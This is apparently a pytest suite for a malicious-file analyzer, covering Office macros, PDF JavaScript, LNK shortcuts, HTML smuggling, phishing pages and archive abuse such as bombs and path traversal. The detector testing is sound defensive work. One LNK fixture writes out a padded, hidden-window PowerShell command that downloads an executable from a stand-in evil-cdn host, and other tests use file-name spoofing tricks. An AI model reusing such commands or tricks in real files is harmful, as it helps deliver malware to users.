"""File analyzers (engine run in-process; the real sandbox is in test_sandbox.py)."""

from __future__ import annotations

from importlib import resources
from pathlib import Path

import pytest

from checker.files import yarascan
from checker.files.engine import Context, analyze
from checker.files.protocol import Limits, WorkerResult
from checker.filetypes import identify

from . import file_samples as fs


def run(data: bytes, name: str | None = None, passwords: list[str] | None = None,
        limits: Limits | None = None) -> WorkerResult:  # fmt: skip
    ctx = Context(limits=limits or Limits(), passwords=list(passwords or []))
    rules = str(resources.files("checker.data").joinpath("yara", "checker-tool.yar"))
    ctx.rules = yarascan.compile_rules([rules], ctx.result.errors)
    analyze(data, name, ctx)
    ctx.result.iocs = ctx.iocs
    return ctx.result


def ids(result: WorkerResult) -> set[str]:
    return {f.id for f in result.findings}


# --- identification ------------------------------------------------------------
@pytest.mark.parametrize(
    ("data", "name", "kind"),
    [
        (fs.fake_pe(), "x.bin", "pe"),
        (fs.remote_template_docx(), "a.docx", "ooxml"),
        (fs.zip_bytes({"a.txt": b"x"}), "a.zip", "zip"),
        (fs.pdf_with_js(), "a.pdf", "pdf"),
        (fs.lnk("cmd.exe", "/c x"), "a.lnk", "lnk"),
        (fs.onenote(b"x"), "a.one", "onenote"),
        (fs.phishing_html(), "a.html", "html"),
        (fs.svg_with_script(), "a.svg", "svg"),
        (b"MsgBox 1", "a.vbs", "script"),
        (fs.vba_source(), "Module1.bas", "vba"),
        (b"just words here", "notes.txt", "text"),
        (b"\x00\x01\x02binary", "blob", "unknown"),
    ],
)
def test_identify(data: bytes, name: str, kind: str) -> None:
    assert identify(data, name) == kind


# --- file types -------------------------------------------------------------------
def test_eicar_yara() -> None:
    result = run(fs.EICAR, "eicar.com")
    assert [m.rule for m in result.yara] == ["CT_EICAR_Test_File"]
    assert result.yara[0].score == 75


def test_benign_pe_has_facts_but_no_alarm() -> None:
    data = fs.benign_pe()
    if data is None:
        pytest.skip("no benign PE sample available")
    result = run(data, "launcher.exe")
    assert result.detected_type == "pe"
    assert result.facts["pe_kind"] == "EXE" and isinstance(result.facts["pe_imphash"], str)
    assert "file.pe_injection_imports" not in ids(result)


def test_malformed_pe_is_reported_not_fatal() -> None:
    result = run(fs.fake_pe(), "broken.exe")
    assert result.errors and "pe analyzer failed" in result.errors[0]


def test_vba_macro() -> None:
    result = run(fs.vba_source(), "Module1.bas")
    assert "file.macro_autoexec_suspicious" in ids(result)
    assert result.code_preview and "AutoOpen" in result.code_preview
    assert "https://dl.evil-cdn.example/payload.exe" in result.iocs


def test_remote_template_injection() -> None:
    result = run(fs.remote_template_docx(), "invoice.docx")
    assert "file.office_external_reference" in ids(result)
    assert "https://templates.evil-cdn.example/t.dotm" in result.iocs
    assert not any("openxmlformats" in i for i in result.iocs)  # schema noise dropped


def test_dde() -> None:
    assert "file.office_dde" in ids(run(fs.dde_docx(), "letter.docx"))


@pytest.mark.parametrize("obfuscated", [False, True])
def test_pdf_javascript_in_compressed_stream(obfuscated: bool) -> None:
    result = run(fs.pdf_with_js(obfuscated), "statement.pdf")
    found = ids(result)
    assert {"file.pdf_javascript", "file.pdf_auto_action"} <= found
    assert ("file.pdf_name_obfuscation" in found) is obfuscated
    assert "https://pdf-phish.evil-cdn.example/login" in result.iocs
    assert result.code_preview and "app.alert" in result.code_preview


def test_clean_pdf() -> None:
    result = run(fs.clean_pdf(), "report.pdf")
    assert not result.findings and result.facts["pdf_pages"] == 1


def test_batch_with_encoded_powershell() -> None:
    result = run(fs.malicious_bat(), "update.bat")
    found = ids(result)
    assert {
        "file.script_encoded_powershell",
        "file.lolbin_abuse",
        "file.script_downloader",
    } <= found
    assert "https://stage2.evil-cdn.example/a.ps1" in result.iocs  # found in the decoded layer
    assert "198.51.100.20" not in result.iocs  # documentation range: not public


def test_lnk_launching_powershell() -> None:
    data = fs.lnk(
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        " " * 260 + "-w hidden -c iwr https://lnk.evil-cdn.example/x -o $env:TEMP\\x.exe",
        icon="C:\\Users\\Public\\invoice.pdf",
    )
    result = run(data, "Invoice.pdf.lnk")
    lnk = next(f for f in result.findings if f.id == "file.lnk_command")
    assert any("padded" in e for e in lnk.evidence) and any("icon" in e for e in lnk.evidence)
    assert "file.lolbin_abuse" in ids(result)  # hidden window
    assert result.facts["lnk_relative_path"].endswith("powershell.exe")


def test_html_smuggling_payload_is_extracted_and_analyzed() -> None:
    result = run(fs.smuggling_html(), "Invoice.html")
    found = ids(result)
    assert {"file.html_smuggling", "file.contains_executable", "file.double_extension"} <= found
    paths = [m.path for m in result.members]
    assert "Invoice.html > Invoice.zip" not in paths  # analyzed in memory, named from download=
    assert any(p.endswith("Invoice.zip > Invoice.pdf.exe") for p in paths)
    assert any(m.rule == "CT_HTML_Smuggling" for m in result.yara)
    assert "file.script_obfuscation" not in found  # HTML scores obfuscation once, itself


def test_phishing_page() -> None:
    result = run(fs.phishing_html(), "login.htm")
    form = next(f for f in result.findings if f.id == "file.html_credential_form")
    assert form.strength == 1.0 and any("pre-filled" in e for e in form.evidence)
    assert "file.exfil_endpoint" in ids(result)


def test_svg_script() -> None:
    assert {"file.svg_script", "file.html_redirect"} <= ids(run(fs.svg_with_script(), "logo.svg"))


def test_onenote_embedded_script() -> None:
    result = run(fs.onenote(fs.malicious_bat()), "Document.one")
    found = ids(result)
    assert {"file.onenote_embedded_file", "file.script_encoded_powershell"} <= found
    assert result.members[0].path == "embedded file 1"


# --- archives --------------------------------------------------------------------
def test_zip_with_program_and_traversal() -> None:
    data = fs.zip_bytes({"docs/readme.txt": b"hello", "../evil.exe": fs.fake_pe()})
    result = run(data, "docs.zip")
    found = ids(result)
    assert {"file.contains_executable", "file.archive_path_traversal"} <= found
    assert result.facts["archive_entries"] == 2
    assert all(m.sha256 for m in result.members)


def test_zip_bomb_not_unpacked() -> None:
    result = run(fs.zip_bomb(), "big.zip")
    assert "file.archive_bomb" in ids(result)
    assert not result.members  # never extracted


def test_nesting_limit() -> None:
    l3 = fs.zip_bytes({"payload.exe": fs.fake_pe()})
    l2 = fs.zip_bytes({"l3.zip": l3})
    l1 = fs.zip_bytes({"l2.zip": l2})
    outer = fs.zip_bytes({"l1.zip": l1})
    result = run(outer, "outer.zip", limits=Limits(max_depth=2))
    by_path = {m.path: m for m in result.members}
    # Depth 3 is still listed (hash for lookups) but, being a container, not opened.
    assert "not_opened_nesting_limit" in by_path["l1.zip > l2.zip > l3.zip"].flags
    assert not any(p.endswith("payload.exe") for p in by_path)


def test_member_limit() -> None:
    data = fs.zip_bytes({f"f{i}.txt": b"x" for i in range(30)})
    result = run(data, "many.zip", limits=Limits(max_members=10))
    assert len(result.members) == 10 and "member_limit" in result.facts


def test_total_budget_stops_unpacking() -> None:
    data = fs.zip_bytes({f"part{i}.bin": bytes([i]) * 3_000_000 for i in range(5)})
    result = run(data, "parts.zip", limits=Limits(max_total_bytes=7_000_000))
    opened = [m for m in result.members if m.sha256]
    assert len(opened) <= 2
    assert any("not_opened_too_large" in m.flags for m in result.members)


def test_encrypted_zip_with_and_without_password(tmp_path: Path) -> None:
    data = fs.encrypted_zip(
        tmp_path, {"run.vbs": b'CreateObject("WScript.Shell").Run "calc"'}, "1234"
    )
    if data is None:
        pytest.skip("zip CLI not available")
    locked = run(data, "locked.zip")
    enc = next(f for f in locked.findings if f.id == "file.archive_encrypted")
    assert enc.strength == 1.0 and locked.members[0].sha256 is None
    opened = run(data, "locked.zip", passwords=["wrong", "1234"])
    assert opened.members[0].sha256 and "opened_with_password" in opened.members[0].flags
    assert "file.script_execution" in ids(opened)


def test_encrypted_7z_with_password() -> None:
    data = fs.encrypted_7z({"stage.bat": fs.malicious_bat()}, "infected")
    locked = run(data, "a.7z")
    assert "file.archive_encrypted" in ids(locked)
    opened = run(data, "a.7z", passwords=["nope", "infected"])
    assert "file.script_encoded_powershell" in ids(opened)


def test_gzip_inner_file() -> None:
    result = run(fs.gzip_bytes(fs.malicious_bat()), "update.bat.gz")
    assert result.members[0].path == "update.bat"
    assert "file.script_encoded_powershell" in ids(result)


# --- names --------------------------------------------------------------------------
@pytest.mark.parametrize(
    ("name", "data", "finding"),
    [
        ("invoice.pdf.exe", fs.fake_pe(), "file.double_extension"),
        ("report\u202efdp.exe", fs.fake_pe(), "file.filename_spoofing"),
        ("statement.pdf", b"<!DOCTYPE html><html>x</html>", "file.type_mismatch"),
    ],
)
def test_name_tricks(name: str, data: bytes, finding: str) -> None:
    assert finding in ids(run(data, name))


def test_docx_is_not_a_type_mismatch() -> None:
    assert "file.type_mismatch" not in ids(run(fs.remote_template_docx(), "a.docx"))


# --- archive edge cases ------------------------------------------------------------
def _patch_zip_method(data: bytes, method: int) -> bytes:
    """Rewrite the compression method in every local and central header."""
    out = bytearray(data)
    for sig, off in ((b"PK\x03\x04", 8), (b"PK\x01\x02", 10)):
        pos = out.find(sig)
        while pos != -1:
            out[pos + off : pos + off + 2] = method.to_bytes(2, "little")
            pos = out.find(sig, pos + 4)
    return bytes(out)


def test_zip_unsupported_method_is_flagged_not_aborted() -> None:
    raw = zipfile_stored({"a.txt": b"hello", "b.exe": fs.fake_pe()})
    result = run(_patch_zip_method(raw, 9), "d64.zip")  # Deflate64
    assert len(result.members) == 2
    assert all("not_opened_unsupported_method" in m.flags for m in result.members)
    assert "file.contains_executable" in ids(result)  # still judged by name
    assert "file.archive_bomb" not in ids(result)


def test_zip_member_lying_about_size_skips_only_that_member() -> None:
    # zipfile stops at the declared size, so the lie surfaces as a CRC error.
    big = b"A" * 2_000_000
    raw = zipfile_stored({"big.bin": big, "small.bat": fs.malicious_bat()})
    # Make big.bin claim to be 10 bytes in both headers.
    data = bytearray(raw)
    for sig, off in ((b"PK\x03\x04", 22), (b"PK\x01\x02", 24)):
        pos = data.find(sig)
        data[pos + off : pos + off + 4] = (10).to_bytes(4, "little")
    result = run(bytes(data), "lie.zip", limits=Limits(max_member_bytes=1_000_000))
    by_name = {m.path: m for m in result.members}
    assert "not_opened_corrupt" in by_name["big.bin"].flags
    assert by_name["small.bat"].sha256  # the rest of the archive was still analyzed


def test_multi_member_gzip() -> None:
    data = fs.gzip_bytes(b"echo first part\r\n") + fs.gzip_bytes(fs.malicious_bat())
    result = run(data, "joined.bat.gz")
    assert "file.script_encoded_powershell" in ids(result)


def test_corrupt_7z_is_not_called_encrypted() -> None:
    data = fs.encrypted_7z({"a.txt": b"hello"}, "pw")
    plain = bytearray(seven_zip({"a.txt": b"hello world" * 100}))
    plain[40:60] = b"\xff" * 20  # smash the packed stream / header
    result = run(bytes(plain), "broken.7z")
    assert "file.archive_encrypted" not in ids(result)
    assert "file.archive_encrypted" in ids(run(data, "locked.7z"))


def test_7z_member_limit_does_not_abort() -> None:
    data = seven_zip({f"f{i}.txt": b"x" for i in range(30)})
    result = run(data, "many.7z", limits=Limits(max_members=10))
    assert len(result.members) == 10 and "member_limit" in result.facts
    assert "file.archive_bomb" not in ids(result)


def test_7z_oversize_member_is_skipped() -> None:
    data = seven_zip({"big.bin": b"B" * 2_000_000, "run.bat": fs.malicious_bat()})
    result = run(data, "mixed.7z", limits=Limits(max_member_bytes=1_000_000))
    by_name = {m.path: m for m in result.members}
    assert "not_opened_too_large" in by_name["big.bin"].flags
    assert "file.script_encoded_powershell" in ids(result)


def zipfile_stored(members: dict[str, bytes]) -> bytes:
    import io
    import zipfile

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as zf:
        for name, data in members.items():
            zf.writestr(name, data)
    return buf.getvalue()


def seven_zip(members: dict[str, bytes]) -> bytes:
    import io

    import py7zr

    buf = io.BytesIO()
    with py7zr.SevenZipFile(buf, "w") as arc:
        for name, data in members.items():
            arc.writestr(data, name)
    return buf.getvalue()


def test_onenote_skips_pictures_and_reports_names() -> None:
    png = b"\x89PNG\r\n\x1a\n" + b"\x00" * 40
    names = "invoice.hta".encode("utf-16-le") + b"\x00\x00"
    data = fs.onenote(png)[:-16] + b"\x00" * 8 + names + fs.onenote(fs.malicious_bat())[80:]
    result = run(data, "Doc.one")
    assert result.facts["onenote_embedded_files"] == 1
    assert result.facts["onenote_images"] == 1
    assert "invoice.hta" in str(result.facts["onenote_file_names"])
    only_pic = run(fs.onenote(png), "pic.one")
    assert "file.onenote_embedded_file" not in ids(only_pic)
